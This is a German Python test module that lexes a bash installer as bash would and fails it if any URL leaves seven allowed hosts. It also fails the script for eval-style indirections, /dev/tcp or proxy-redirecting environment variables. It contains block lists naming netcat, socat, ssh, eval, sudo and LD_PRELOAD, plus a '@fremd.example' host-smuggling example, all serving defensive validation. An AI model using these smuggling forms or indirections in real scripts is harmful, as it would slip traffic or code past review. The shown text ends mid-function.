"""A1229 «Adresse so, wie die Shell sie liest»: die Host-Prüfung von ``install-linux.sh`` nach Shell-Regeln.

Die Textprüfung aus A1206 (``tests/test_a1178_linux_paket.py``) las Adressen im Rohtext und schnitt am
ersten Anführungszeichen ab. bash setzt aber ``"https://download.blender.org"@fremd.example/x`` zu
einem Wort zusammen, dessen Ziel fremd.example ist (G-A1206 R2). Diese Probe liest das Skript so, wie
bash es liest:

1. Ein kleiner Lexer zerlegt den Text in Wörter, Operatoren, Kommentare und Here-Dokumente. Er kennt
   Anführung (``'…'``, ``"…"``, ``$'…'``, ``$"…"``), Rückstrich, Zeilenfortsetzung, Erweiterungen
   (``$x``, ``${…}``, ``$(…)``, ``$((…))``, Backticks, ``<(…)``) und Here-Dokumente.
2. Jedes Wort wird danach mit ``shlex.split`` nach Shell-Regeln zu genau einem Wort zusammengesetzt
   (Anführung entfernt, Teile verkettet). ``$'…'`` wird vorher wie von bash dekodiert. Jede
   Erweiterung, die erst zur Laufzeit feststeht, bleibt als Marke im Wort stehen.
3. Jede Adresse in einem Wort wird erst dann mit ``urlsplit(...).hostname`` gelesen. Eine Adresse mit
   Marke, Benutzerteil, Rückstrich, Steuerzeichen, fremdem Schema oder fremdem Host ist rot.
4. Abrufbefehle (curl, wget, jeder andere Netzbefehl, pip, das eingebettete Python mit urllib) werden
   als Befehle erkannt; ihre Argumente müssen zur Prüfzeit feststehen. Einzige Ausnahme ist die eine
   feste Liste im Skript (das Here-Dokument ``TABELLE`` in ``b_tabelle``), die diese Probe selbst
   auswertet: ``b_hole "$adresse"`` ist grün, weil ``adresse`` nur aus dieser Liste gelesen wird
   (Ankerzeilen unten, jede Änderung an der Kette macht die Probe rot).
5. Umwege, mit denen bash Text als Code ausführt (eval, bash -c, source, trap mit Text, awk system,
   sed e, Befehl aus Variable, /dev/tcp, Umgebungsvariablen für Proxy und Paketindex), sind rot.
6. Ab A1233 Runde 2 liest die Erlaubnisliste das Skript zusätzlich so, wie bash selbst es versteht: auf der
   kanonischen Form ``bash --pretty-print`` (Zeilenfortsetzung, Anführung und Here-Dokumente von bash
   aufgelöst). Der eigene Lexer muss dort dieselben Erweiterungen und Befehle finden wie im Rohtext, und
   eine Zeilenfortsetzung ist im Rohtext nur am Wortende nach Leerraum erlaubt (``erlaubnis_befunde``).

Die Probe ist bewusst eng (fail-closed): was sie nicht sicher lesen kann, ist rot.
"""

from __future__ import annotations

import ast
import functools
import os
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import urllib.parse
from collections import Counter
from dataclasses import dataclass, field
from pathlib import Path

import pytest

WURZEL = Path(__file__).resolve().parents[1]
SKRIPT = WURZEL / "packaging" / "linux" / "install-linux.sh"
ANFORDERUNGEN = WURZEL / "packaging" / "linux" / "anforderungen-linux.txt"

#: Dieselben sieben Hosts wie ``ERLAUBTE_HOSTS_SKRIPT`` in ``test_a1178_linux_paket.py`` (Entscheid
#: Steuerung 19.12.2026 13:05 UTC). Doppelt geführt, damit keine Datei die andere beim Sammeln braucht;
#: ``test_a1178_linux_paket.test_die_host_listen_sind_gleich`` hält beide gleich.
ERLAUBTE_HOSTS = frozenset({
    "download.blender.org", "www.blender.org", "pypi.org", "polyhaven.com", "dl.polyhaven.org",
    "ambientcg.com", "ollama.com",
})

MARKE_AUF, MARKE_ZU = "\ue000", "\ue001"
_OPS = ("<<<", "<<-", ";;&", "&>>", "<<", ">>", "&&", "||", ";;", ";&", "|&", "&>", ">&", "<&", "<>",
        ">|", "<(", ">(", "(", ")", ";", "&", "|", "<", ">")
_UMLEITUNG = {"<", ">", ">>", "&>", "&>>", ">&", "<&", "<>", ">|", "<<<"}
_TRENNER = {"\n", ";", "&", "&&", "||", "|", "|&", ";;", ";&", ";;&", "(", ")"}
_SCHLUESSELWOERTER = {"if", "then", "else", "elif", "fi", "do", "done", "while", "until", "!", "{", "}",
                      "function", "time"}

#: Befehle, die etwas aus dem Netz holen oder eine Verbindung öffnen. curl und wget sind mit festen,
#: erlaubten Adressen zulässig; alle anderen sind im Skript rot (es braucht sie nicht).
ABRUFER = {"curl", "wget"}
NETZBEFEHLE = {
    "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp", "sftp", "rsync", "ftp", "tftp", "lftp",
    "git", "svn", "hg", "aria2c", "axel", "http", "https", "httpie", "xh", "lynx", "links", "w3m",
    "elinks", "fetch", "docker", "podman", "apt", "apt-get", "dnf", "yum", "zypper", "pacman", "snap",
    "flatpak", "npm", "npx", "yarn", "pnpm", "gem", "cargo", "go", "conda", "mamba", "micromamba", "uv",
    "pipx", "pip", "pip3", "easy_install", "ollama", "openssl", "dig", "nslookup", "host", "ping",
    "busybox", "torsocks", "proxychains", "proxychains4", "xdg-open", "open", "gio", "sensible-browser",
}
#: Befehle, die Text als Code ausführen oder einen anderen Befehl vorschieben: im Skript rot.
UMWEGE = {
    "eval", "source", ".", "bash", "sh", "zsh", "ksh", "dash", "fish", "csh", "tcsh", "exec", "env",
    "xargs", "alias", "unalias", "hash", "enable", "builtin", "nohup", "setsid", "timeout", "sudo", "doas",
    "su", "runuser", "perl", "ruby", "node", "nodejs", "php", "lua", "tclsh", "expect", "script",
    "parallel", "watch", "at", "batch", "crontab", "systemd-run", "nsenter", "chroot", "stdbuf", "nice",
    "ionice", "coproc", "shopt", "unset",
}
#: A1232 R2: ``exec`` steht nur in den drei Ankerzeilen, in denen das Skript sein letztes Wort dem Modul gibt
#: (Argumentlisten roh, genau; ausserhalb von Funktionen). Jede andere Form ist ein Umweg und rot: ``exec`` mit
#: Umleitung (``exec 3<>…``), mit anderem Befehl, mit anderen Argumenten, in einer Funktion.
ERLAUBTE_EXEC = frozenset({
    ('"$vpy"', "-I", "-m", "aiimaging.bausteine"),
    ('"$ziel/bin/python"', "-I", "-m", "aiimaging.bausteine"),
    ('"$ziel/bin/python"', "-I", "-m", "aiimaging.bausteine", "--zeigen"),
})
#: Variable Befehlswörter, die das Skript als Python bzw. als Visbox selbst aufruft.
INTERPRETER_VARIABLEN = {"$python", "$vpy", "$venv/bin/python", "$ziel/bin/python", "$(b_ifc_python)", "$1"}
VISBOX_VARIABLEN = {"$ziel/bin/visbox"}
#: Umgebungsvariablen, die Abrufer, pip oder Python auf einen anderen Rechner lenken; nie setzen.
_VERBOTENE_NAMEN = re.compile(
    r"^(?:PIP_\w*|UV_\w*|\w*_proxy|\w*_PROXY|CURL_HOME|CURL_CA_BUNDLE|WGETRC|SSL_CERT_FILE|SSL_CERT_DIR|"
    r"REQUESTS_CA_BUNDLE|PYTHON\w*|BASH_ENV|ENV|LD_PRELOAD|LD_LIBRARY_PATH|HOSTALIASES|RES_OPTIONS|"
    r"LOCALDOMAIN|PATH|GIT_\w*|NETRC|HOME|XDG_CONFIG_HOME|VISBOX_BAUSTEINE_TABELLE|VISBOX_IFC_ANFORDERUNGEN)$")
#: Optionen, die curl bzw. wget im Skript tragen dürfen (ohne Wert bzw. mit Dateiwert).
_ABRUF_SCHALTER = {"--fail", "--silent", "--show-error", "--location", "--remote-name", "-q", "--quiet",
                   "--proto==https", "--proto", "=https", "--tlsv1.2", "--https-only"}
_ABRUF_SCHALTER_KURZ = re.compile(r"^-[fsSLOq#]+$")
_ABRUF_MIT_DATEI = {"-o", "--output", "--output-document", "-P", "--directory-prefix"}
_PIP_SCHALTER = {"--disable-pip-version-check", "--require-hashes", "--only-binary=:all:", "--no-deps",
                 "--isolated"}   # A1229 R2: pip ohne pip.conf und ohne PIP_*-Umgebung
_PIP_DATEIEN = {"$anf", "$hier/anforderungen-linux.txt"}
_PIP_PAKETE = {"$whl"}
_PY_NETZ = re.compile(r"^(urllib|http|socket|ssl|requests|urllib3|httpx|aiohttp|ftplib|smtplib|poplib|"
                      r"imaplib|telnetlib|xmlrpc|asyncio|subprocess|pip|webbrowser|multiprocessing|ctypes)\b")
_PY_AUFRUFE_ROT = {"exec", "eval", "compile", "__import__", "system", "popen", "spawn", "execv", "execl",
                   "execvp", "import_module"}
_SCHEMA = re.compile(r"(?i)(?<![A-Za-z0-9+.\-])([a-z][a-z0-9+.\-]*):(?://|\\\\|/\\|\\/)")


@dataclass
class Wort:
    roh: str            # die Stelle im Quelltext, wie sie dasteht
    wort: str           # nach Shell-Regeln zusammengesetzt (shlex.split), Erweiterungen als Marke
    start: int
    ende: int
    glob: bool = False  # ungequotetes * ? [ { im Wort: bash kann es zur Laufzeit anders lesen


@dataclass
class Op:
    op: str
    start: int


@dataclass
class HereDok:
    begrenzer: str
    gequotet: bool
    koerper: str
    start: int


@dataclass
class Lesung:
    tokens: list = field(default_factory=list)
    innen: list = field(default_factory=list)       # Code aus $(…), `…`, <(…)
    daten: list = field(default_factory=list)       # Wörter aus Feld-Zuweisungen x=(…)
    datenwoerter: list = field(default_factory=list)
    ausdruecke: list = field(default_factory=list)  # Rohtext je Marke
    heredocs: list = field(default_factory=list)
    befunde: list = field(default_factory=list)


class Unlesbar(ValueError):
    pass


# --------------------------------------------------------------------------- Lexer

def _klammer_ende(text: str, i: int, auf: str, zu: str) -> int:
    """Index der schliessenden Klammer zu ``auf`` ab ``i`` (nach der öffnenden), mit Anführung."""
    tiefe, n = 1, len(text)
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
            continue
        if auf == "{" and c in "'\"":
            # A1236: bash nimmt in einer Erweiterung ``${…}`` eine Anführung ernst (``${v:-'}'}`` ist ein Wort),
            # der Lexer endete am ersten ``}`` (G-A1233 R2). Fail-closed statt nachgebaut: das echte Skript
            # nutzt dort keine Anführung (``'``, ``"``, ``$'``, ``$"``), jede ist rot.
            raise Unlesbar("Anführung in ${…}")
        if c == "'" and auf != "{":
            j = text.find("'", i + 1)
            if j < 0:
                raise Unlesbar("offenes einfaches Anführungszeichen")
            i = j + 1
            continue
        if c == '"':
            i = _dq_ende(text, i + 1) + 1
            continue
        if c == "`":
            j = _backtick_ende(text, i + 1)
            i = j + 1
            continue
        if text.startswith("$(", i) or text.startswith("${", i):
            k = "(" if text[i + 1] == "(" else "{"
            i = _klammer_ende(text, i + 2, k, ")" if k == "(" else "}") + 1
            continue
        if c == auf:
            tiefe += 1
        elif c == zu:
            tiefe -= 1
            if tiefe == 0:
                return i
        i += 1
    raise Unlesbar(f"keine schliessende {zu}")


def _dq_ende(text: str, i: int) -> int:
    n = len(text)
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
            continue
        if c == '"':
            return i
        if text.startswith("$(", i) or text.startswith("${", i):
            k = text[i + 1]
            i = _klammer_ende(text, i + 2, k, ")" if k == "(" else "}") + 1
            continue
        if c == "`":
            i = _backtick_ende(text, i + 1) + 1
            continue
        i += 1
    raise Unlesbar("offenes doppeltes Anführungszeichen")


def _backtick_ende(text: str, i: int) -> int:
    n = len(text)
    while i < n:
        if text[i] == "\\":
            i += 2
            continue
        if text[i] == "`":
            return i
        i += 1
    raise Unlesbar("offener Backtick")


_ANSI = {"a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r", "t": "\t",
         "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?"}


def _ansi_c(text: str, i: int) -> tuple[str, int]:
    """``$'…'`` ab ``i`` (nach ``$'``) wie bash dekodieren; liefert (Inhalt, Index nach dem ``'``)."""
    aus, n = [], len(text)
    while i < n:
        c = text[i]
        if c == "'":
            return "".join(aus), i + 1
        if c != "\\":
            aus.append(c)
            i += 1
            continue
        d = text[i + 1:i + 2]
        if d in _ANSI:
            aus.append(_ANSI[d])
            i += 2
        elif d in "01234567" and d:
            m = re.match(r"[0-7]{1,3}", text[i + 1:])
            aus.append(chr(int(m.group(), 8) & 0xFF))
            i += 1 + len(m.group())
        elif d == "x":
            m = re.match(r"[0-9A-Fa-f]{1,2}", text[i + 2:])
            if not m:
                aus.append("\\x")
                i += 2
            else:
                aus.append(chr(int(m.group(), 16)))
                i += 2 + len(m.group())
        elif d in ("u", "U"):
            m = re.match(r"[0-9A-Fa-f]{1,%d}" % (4 if d == "u" else 8), text[i + 2:])
            if not m:
                aus.append("\\" + d)
                i += 2
            else:
                aus.append(chr(int(m.group(), 16)))
                i += 2 + len(m.group())
        elif d == "c":
            aus.append(chr(ord(text[i + 2:i + 3] or "@") & 0x1F))
            i += 3
        else:
            aus.append("\\" + d)
            i += 2
    raise Unlesbar("offenes $'…'")


def _heredoc_als_dq(koerper: str) -> str:
    """Körper eines ungequoteten Here-Dokuments als Inhalt von ``"…"`` (A1233 R2). bash nimmt dort ``\\`` nur
    vor ``$``, Backtick, ``\\`` und Zeilenumbruch als Rückstrich (die Fortsetzung entfällt); ``"`` und jeder
    andere Rückstrich sind Text. Vorher wurde nur ``"`` geschützt, und ``\\"`` im Körper beendete die
    Lesung nach dem ersten Wort (der Rest, etwa ``${v:$d}``, blieb ungelesen)."""
    aus, i, n = [], 0, len(koerper)
    while i < n:
        c = koerper[i]
        if c == "\\":
            d = koerper[i + 1:i + 2]
            if d == "\n":
                i += 2
                continue
            aus.append("\\" + d if d in ("$", "`", "\\") else "\\\\")
            i += 2 if d in ("$", "`", "\\") else 1
            continue
        aus.append('\\"' if c == '"' else c)
        i += 1
    return "".join(aus)


def _ersetzungen(text: str) -> list[str]:
    """Code jeder Befehlsersetzung ``$(…)``/Backticks in einem Ausdruck wie ``${X:-$(…)}`` (wird ausgeführt)."""
    aus, i = [], 0
    while i < len(text):
        if text.startswith("$(", i) and not text.startswith("$((", i):
            j = _klammer_ende(text, i + 2, "(", ")")
            aus.append(text[i + 2:j])
            i = j + 1
        elif text[i] == "`":
            j = _backtick_ende(text, i + 1)
            aus.append(text[i + 1:j])
            i = j + 1
        else:
            i += 1
    return aus


class _Lexer:
    def __init__(self, text: str, lesung: Lesung, versatz: int = 0):
        self.t, self.l, self.v = text, lesung, versatz

    def marke(self, roh: str, innen: str | None) -> str:
        if innen is not None:
            self.l.innen.append(innen)
        self.l.ausdruecke.append(roh)
        return f"{MARKE_AUF}{len(self.l.ausdruecke) - 1}{MARKE_ZU}"

    def erweiterung(self, i: int) -> tuple[str, int]:
        """``$…`` ab ``i``: liefert (Normalform, neuer Index)."""
        t = self.t
        if t.startswith("$((", i):
            j = _klammer_ende(t, i + 2, "(", ")")
            self.l.innen.extend(_ersetzungen(t[i + 3:j - 1]))
            return self.marke(t[i:j + 1], None), j + 1
        if t.startswith("$(", i):
            j = _klammer_ende(t, i + 2, "(", ")")
            return self.marke(t[i:j + 1], t[i + 2:j]), j + 1
        if t.startswith("${", i):
            j = _klammer_ende(t, i + 2, "{", "}")
            self.l.innen.extend(_ersetzungen(t[i + 2:j]))
            return self.marke(t[i:j + 1], None), j + 1
        if t.startswith("$[", i):
            j = _klammer_ende(t, i + 2, "[", "]")
            self.l.innen.extend(_ersetzungen(t[i + 2:j]))
            return self.marke(t[i:j + 1], None), j + 1
        m = re.match(r"\$(?:[A-Za-z_][A-Za-z0-9_]*|[0-9@*#?$!\-])", t[i:])
        if m:
            return self.marke(m.group(), None), i + len(m.group())
        return "$", i + 1

    def wort(self, i: int) -> tuple[Wort, int]:
        t, n, start = self.t, len(self.t), i
        norm, glob = [], False
        while i < n:
            c = t[i]
            if c in " \t\n;&|()<>":
                break
            if c == "\\":
                if t[i + 1:i + 2] == "\n":
                    i += 2
                    continue
                norm.append(t[i:i + 2])
                i += 2
                continue
            if c == "'":
                j = t.find("'", i + 1)
                if j < 0:
                    raise Unlesbar("offenes einfaches Anführungszeichen")
                norm.append(t[i:j + 1])
                i = j + 1
                continue
            if t.startswith("$'", i):
                inhalt, i = _ansi_c(t, i + 2)
                norm.append("'" + inhalt.replace("'", "'\\''") + "'")
                continue
            if t.startswith('$"', i):
                i += 1
                continue
            if c == '"':
                norm.append('"')
                i += 1
                while True:
                    if i >= n:
                        raise Unlesbar("offenes doppeltes Anführungszeichen")
                    c = t[i]
                    if c == '"':
                        norm.append('"')
                        i += 1
                        break
                    if c == "\\":
                        d = t[i + 1:i + 2]
                        if d == "\n":
                            i += 2
                        elif d in "$`":
                            norm.append(d)
                            i += 2
                        else:
                            norm.append(t[i:i + 2])
                            i += 2
                        continue
                    if c == "$":
                        s, i = self.erweiterung(i)
                        norm.append(s)
                        continue
                    if c == "`":
                        j = _backtick_ende(t, i + 1)
                        norm.append(self.marke(t[i:j + 1], t[i + 1:j]))
                        i = j + 1
                        continue
                    norm.append(c)
                    i += 1
                continue
            if c == "$":
                s, i = self.erweiterung(i)
                norm.append(s)
                continue
            if c == "`":
                j = _backtick_ende(t, i + 1)
                norm.append(self.marke(t[i:j + 1], t[i + 1:j]))
                i = j + 1
                continue
            if c in "*?[{}":
                glob = True
            norm.append(c)
            i += 1
        if i < n and t[i] == "(" and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*(\[.*?\])?\+?=", t[start:i]):
            j = _klammer_ende(t, i + 1, "(", ")")   # Feld-Zuweisung x=(…): Daten, kein Befehl
            self.l.daten.append(t[i + 1:j])
            norm.append(self.marke(t[i:j + 1], None))
            i = j + 1
        roh = t[start:i]
        try:
            teile = shlex.split("".join(norm), posix=True)
        except ValueError as e:
            raise Unlesbar(f"shlex liest «{roh}» nicht: {e}") from e
        if len(teile) != 1:
            # ein leeres Wort ("") ergibt [""]; mehr als ein Teil kann hier nicht entstehen
            teile = ["".join(teile)]
        return Wort(roh, teile[0], self.v + start, self.v + i, glob and roh not in ("[", "]", "[[", "]]", "{", "}")), i

    def lies(self) -> None:
        t, n, i = self.t, len(self.t), 0
        offen: list[tuple[str, bool, bool, int]] = []
        while i < n:
            c = t[i]
            if c in " \t":
                i += 1
                continue
            if c == "\\" and t[i + 1:i + 2] == "\n":
                i += 2
                continue
            if c == "\n":
                self.l.tokens.append(Op("\n", self.v + i))
                i += 1
                for begrenzer, gequotet, tabs, st in offen:
                    zeilen, kopf = [], i
                    while True:
                        if i >= n:
                            raise Unlesbar(f"Here-Dokument {begrenzer} ohne Ende")
                        j = t.find("\n", i)
                        j = n if j < 0 else j
                        zeile = t[i:j]
                        i = min(j + 1, n)
                        if (zeile.lstrip("\t") if tabs else zeile) == begrenzer:
                            break
                        zeilen.append(zeile)
                    koerper = "\n".join(zeilen)
                    self.l.heredocs.append(HereDok(begrenzer, gequotet, koerper, st))
                    if not gequotet:   # Erweiterungen im Körper wie in "…" lesen, den ganzen Körper
                        dq = '"' + _heredoc_als_dq(koerper) + '"'
                        w, ende = _Lexer(dq, self.l, self.v + kopf).wort(0)
                        if ende != len(dq):
                            raise Unlesbar(f"Körper des Here-Dokuments {begrenzer} nicht ganz lesbar")
                        self.l.datenwoerter.append(w)
                offen = []
                continue
            if c == "#":
                j = t.find("\n", i)
                i = n if j < 0 else j
                continue
            op = next((o for o in _OPS if t.startswith(o, i)), None)
            if op:
                if op in ("<(", ">("):
                    j = _klammer_ende(t, i + 2, "(", ")")
                    self.l.tokens.append(Wort(t[i:j + 1], self.marke(t[i:j + 1], t[i + 2:j]),
                                              self.v + i, self.v + j + 1))
                    i = j + 1
                    continue
                self.l.tokens.append(Op(op, self.v + i))
                i += len(op)
                if op in ("<<", "<<-"):
                    while i < n and t[i] in " \t":
                        i += 1
                    w, i = self.wort(i)
                    self.l.tokens.append(w)
                    offen.append((w.wort, any(q in w.roh for q in "'\"\\"), op == "<<-", self.v + i))
                continue
            w, i = self.wort(i)
            self.l.tokens.append(w)


def lies_shell(text: str) -> Lesung:
    """Den Text wie bash in Wörter zerlegen; Code aus Befehlsersetzungen wird mitgelesen."""
    lesung = Lesung()
    _Lexer(text, lesung).lies()
    gelesen, daten = 0, 0
    while gelesen < len(lesung.innen) or daten < len(lesung.daten):
        unter = Lesung(ausdruecke=lesung.ausdruecke)
        if gelesen < len(lesung.innen):   # Befehlsersetzungen sind Code: mitlesen, auch verschachtelte
            _Lexer(lesung.innen[gelesen], unter).lies()
            gelesen += 1
            lesung.tokens.append(Op("\n", -1))
            lesung.tokens.extend(unter.tokens)
            lesung.tokens.append(Op("\n", -1))
        else:                             # Feldinhalt: nur Wörter
            _Lexer(lesung.daten[daten], unter).lies()
            daten += 1
            lesung.datenwoerter.extend(t for t in unter.tokens if isinstance(t, Wort))
        lesung.datenwoerter.extend(unter.datenwoerter)
        lesung.innen.extend(unter.innen)
        lesung.daten.extend(unter.daten)
        lesung.heredocs.extend(unter.heredocs)
    return lesung


def zurueck(wort: str, lesung: Lesung) -> str:
    """Das zusammengesetzte Wort mit den Erweiterungen im Rohtext (``$ziel/bin/python``)."""
    def ersetze(m):
        roh = lesung.ausdruecke[int(m.group(1))]
        return "$" + roh[2:-1] if re.fullmatch(r"\$\{[A-Za-z_][A-Za-z0-9_]*\}", roh) else roh
    return re.sub(f"{MARKE_AUF}(\\d+){MARKE_ZU}", ersetze, wort)


# --------------------------------------------------------------------------- Adressen

def adresse_rot(url: str, erlaubt=ERLAUBTE_HOSTS) -> str:
    """Leer, wenn die Adresse eindeutig an einen erlaubten Host geht; sonst der Grund (rot)."""
    if MARKE_AUF in url:
        return "Adresse steht erst zur Laufzeit fest (Variable, Befehlsersetzung oder Verkettung)"
    if any(ord(c) < 0x21 or ord(c) == 0x7F for c in url):
        return "Steuer- oder Leerzeichen in der Adresse"
    m = re.match(r"(?i)^([a-z][a-z0-9+.\-]*):", url)
    if not m or m.group(1).lower() not in ("https", "http"):
        return "Schema ist nicht https oder http"
    if not re.match(r"(?i)^https?://", url):
        return "nach dem Schema folgt nicht genau //"
    try:
        teile = urllib.parse.urlsplit(url)
        port = teile.port
    except ValueError:
        return "urlsplit liest die Adresse nicht"
    netz = teile.netloc
    if "@" in netz:
        return "Benutzerteil (@) im Rechnerteil"
    if "\\" in netz or "\\" in url.split("?")[0].split("#")[0]:
        return "Rückstrich in der Adresse"
    if any(ord(c) > 0x7E for c in netz):
        return "Zeichen ausserhalb von ASCII im Rechnerteil"
    host = (teile.hostname or "")
    if netz.lower() != (host if port is None else f"{host}:{port}") and netz.lower() != host + ":":
        return "Rechnerteil ist nicht eindeutig"
    if host not in erlaubt:
        return f"Host {host or '(leer)'} ist nicht erlaubt"
    return ""


def adressen_im_wort(wort: str) -> list[str]:
    """Jede Adresse ``schema://…`` im zusammengesetzten Wort, bis zum nächsten Leerraum."""
    aus = []
    for m in _SCHEMA.finditer(wort):
        anfang = m.start()
        if anfang > 0 and wort[anfang - 1] == MARKE_ZU:
            aus.append(MARKE_AUF + wort[anfang:].split()[0])   # Schema aus einer Erweiterung
            continue
        stueck = re.split(r"[\s]", wort[anfang:], maxsplit=1)[0]
        stueck = stueck.rstrip(").,;:»«\"'")
        aus.append(stueck)
    if re.search(f"{MARKE_ZU}(?:/|\\\\)(?:/|\\\\)", wort):
        aus.append(MARKE_AUF + "://")   # "$P://…": Schema aus Variable
    return aus


# --------------------------------------------------------------------------- Befehle

@dataclass
class Befehl:
    woerter: list           # Wort-Objekte: Befehlswort und Argumente, ohne Umleitungen und Zuweisungen
    zuweisungen: list
    umleitungen: list       # (op, Wort)
    funktion: str


def befehle(lesung: Lesung) -> list[Befehl]:
    """Einfache Befehle aus den Tokens, mit der Funktion, in der sie stehen; case-Muster übersprungen."""
    aus: list[Befehl] = []
    toks = lesung.tokens
    i, n = 0, len(toks)
    funktionen: list[tuple[str, int]] = []
    tiefe = 0
    case_stapel: list[str] = []   # "muster" | "befehl"
    akt: Befehl | None = None

    def neu() -> Befehl:
        return Befehl([], [], [], funktionen[-1][0] if funktionen else "")

    while i < n:
        t = toks[i]
        if case_stapel and case_stapel[-1] == "muster":
            if isinstance(t, Wort) and t.roh == "esac":
                case_stapel.pop()
            elif isinstance(t, Op) and t.op == ")":
                case_stapel[-1] = "befehl"
            i += 1
            continue
        if isinstance(t, Op):
            if t.op in _UMLEITUNG or t.op in ("<<", "<<-"):
                ziel = toks[i + 1] if i + 1 < n and isinstance(toks[i + 1], Wort) else None
                if akt is None:
                    akt = neu()
                if akt.woerter and akt.woerter[-1].roh.isdigit() and akt.woerter[-1].ende == t.start:
                    akt.woerter.pop()   # 2>…: Dateideskriptor, kein Argument
                akt.umleitungen.append((t.op, ziel))
                i += 2 if ziel is not None else 1
                continue
            if akt is not None and (akt.woerter or akt.zuweisungen or akt.umleitungen):
                aus.append(akt)
            akt = None
            if t.op in (";;", ";&", ";;&") and case_stapel:
                case_stapel[-1] = "muster"
            i += 1
            continue
        if akt is None:
            akt = neu()
        if akt.woerter:
            akt.woerter.append(t)
            i += 1
            continue
        roh = t.roh
        if re.match(r"^[A-Za-z_][A-Za-z0-9_]*(\[.*?\])?\+?=", roh):
            akt.zuweisungen.append(t)
            i += 1
            continue
        if akt.zuweisungen or akt.umleitungen:
            akt.woerter.append(t)
            i += 1
            continue
        if roh in _SCHLUESSELWOERTER:
            if roh == "{":
                tiefe += 1
            elif roh == "}":
                tiefe -= 1
                if funktionen and funktionen[-1][1] == tiefe:
                    funktionen.pop()
            i += 1
            continue
        if roh == "[[":
            while i < n and not (isinstance(toks[i], Wort) and toks[i].roh == "]]"):
                i += 1
            i += 1
            akt = None
            continue
        if roh == "case":
            case_stapel.append("muster")
            i += 3   # case WORT in
            akt = None
            continue
        if roh in ("for", "select"):
            while i < n and not (isinstance(toks[i], Op) and toks[i].op in ("\n", ";")):
                i += 1
            akt = None
            continue
        if roh == "esac" and case_stapel:
            case_stapel.pop()
            i += 1
            continue
        if i + 2 < n and isinstance(toks[i + 1], Op) and toks[i + 1].op == "(" and \
                isinstance(toks[i + 2], Op) and toks[i + 2].op == ")":   # NAME ( ) {
            funktionen.append((t.wort, tiefe))
            i += 3
            akt = None
            continue
        akt.woerter.append(t)
        i += 1
    if akt is not None and (akt.woerter or akt.zuweisungen or akt.umleitungen):
        aus.append(akt)
    return aus


# --------------------------------------------------------------------------- Prüfung

def _ist_zeilenumbruch(t) -> bool:
    return isinstance(t, Op) and t.op == "\n"


def _kommandostart(toks: list, k: int) -> bool:
    """Steht an Stelle ``k`` ein Wort, das einen Befehl beginnt (Zeilenanfang, nach einem Operator oder nach
    ``then``, ``else``, ``do``)? Nur dort ist ``if`` oder ``fi`` ein Schlüsselwort und kein Argument."""
    if k == 0:
        return True
    v = toks[k - 1]
    return isinstance(v, Op) or (isinstance(v, Wort) and v.roh in ("then", "else", "do"))


def _exec_ort_befund(lesung: Lesung, kopf: Wort) -> str:
    """A1241 (N1 aus G-A1234): ``exec`` mit erlaubter Argumentliste ist nur an den Stellen grün, an denen das
    echte Skript es braucht: allein auf seiner Zeile (Vorgänger ein Zeilenumbruch, Nachfolger ein Zeilenumbruch)
    und innerhalb eines ``if … fi``. Alles andere (``exec … || true``, ``if true; then exec …; fi``,
    ``{ exec …; }``, ``exec …`` ausserhalb jedes ``if``) ist rot. Leer heisst: die erlaubte Stelle.

    Der Lexer bleibt Frühwarnung (A1236, Ebene 3); tragend ist die Prüfsumme des Skripts."""
    toks = lesung.tokens
    i = next((k for k, t in enumerate(toks) if t is kopf), None)
    if i is None:
        return "Stelle im Skript nicht auffindbar"
    j = i + 1
    while j < len(toks) and isinstance(toks[j], Wort):
        j += 1
    vor = toks[i - 1] if i else None
    nach = toks[j] if j < len(toks) else None
    if not (vor is None or _ist_zeilenumbruch(vor)):
        return f"hinter «{getattr(vor, 'roh', None) or getattr(vor, 'op', '')}» statt auf einer eigenen Zeile"
    if not (nach is None or _ist_zeilenumbruch(nach)):
        return f"vor «{getattr(nach, 'roh', None) or getattr(nach, 'op', '')}» statt vor dem Zeilenende"
    tiefe = 0
    case_stapel: list[str] = []   # je offenem ``case``: "muster" (vor dem ``)``) oder "befehl"
    k = 0
    while k < i:
        t = toks[k]
        if case_stapel and case_stapel[-1] == "muster":
            # A1241 R2 (M1): ``if)`` und ``fi|x)`` sind nur hier, in einer Musterliste innerhalb ``case … esac``,
            # ein Muster; ausserhalb von case schliesst jedes ``fi`` seinen Block, auch vor ``|`` oder ``)``.
            folgt = toks[k + 1] if k + 1 < len(toks) else None
            nach_in = k > 0 and isinstance(toks[k - 1], Wort) and toks[k - 1].roh == "in"   # ``case x in esac``
            if isinstance(t, Wort) and t.roh == "esac" and (_kommandostart(toks, k) or nach_in) \
                    and not (isinstance(folgt, Op) and folgt.op in (")", "|")):
                case_stapel.pop()
            elif isinstance(t, Op) and t.op == ")":
                case_stapel[-1] = "befehl"
            k += 1
            continue
        if isinstance(t, Op):
            if t.op in (";;", ";&", ";;&") and case_stapel:
                case_stapel[-1] = "muster"
        elif isinstance(t, Wort) and _kommandostart(toks, k):
            if t.roh == "case":
                case_stapel.append("muster")
                k += 3   # case WORT in
                continue
            if t.roh == "esac" and case_stapel:
                case_stapel.pop()
            elif t.roh == "if":
                tiefe += 1
            elif t.roh == "fi":
                tiefe -= 1
        k += 1
    if tiefe < 1:
        return "ausserhalb jedes if-Blocks"
    return ""


def _py_befunde(code: str, netz_erlaubt: bool, wo: str) -> list[str]:
    try:
        baum = ast.parse(code)
    except SyntaxError as e:
        return [f"{wo}: Python-Code nicht lesbar ({e.msg})"]
    befunde = []
    for k in ast.walk(baum):
        if isinstance(k, ast.Constant) and isinstance(k.value, str) and re.search(r"(?i)[a-z0-9+.\-]*:[/\\]{2}", k.value):
            befunde.append(f"{wo}: Adresse im Python-Code ({k.value[:60]})")
        namen = []
        if isinstance(k, ast.Import):
            namen = [a.name for a in k.names]
        elif isinstance(k, ast.ImportFrom):
            namen = [k.module or ""]
        for name in namen:
            if _PY_NETZ.match(name) and not netz_erlaubt:
                befunde.append(f"{wo}: Python importiert {name}")
            if name.startswith("importlib") and name != "importlib.metadata":
                befunde.append(f"{wo}: Python importiert {name}")
        if isinstance(k, ast.Call):
            f = k.func
            name = f.attr if isinstance(f, ast.Attribute) else (f.id if isinstance(f, ast.Name) else "")
            if name in _PY_AUFRUFE_ROT:
                befunde.append(f"{wo}: Python ruft {name} auf")
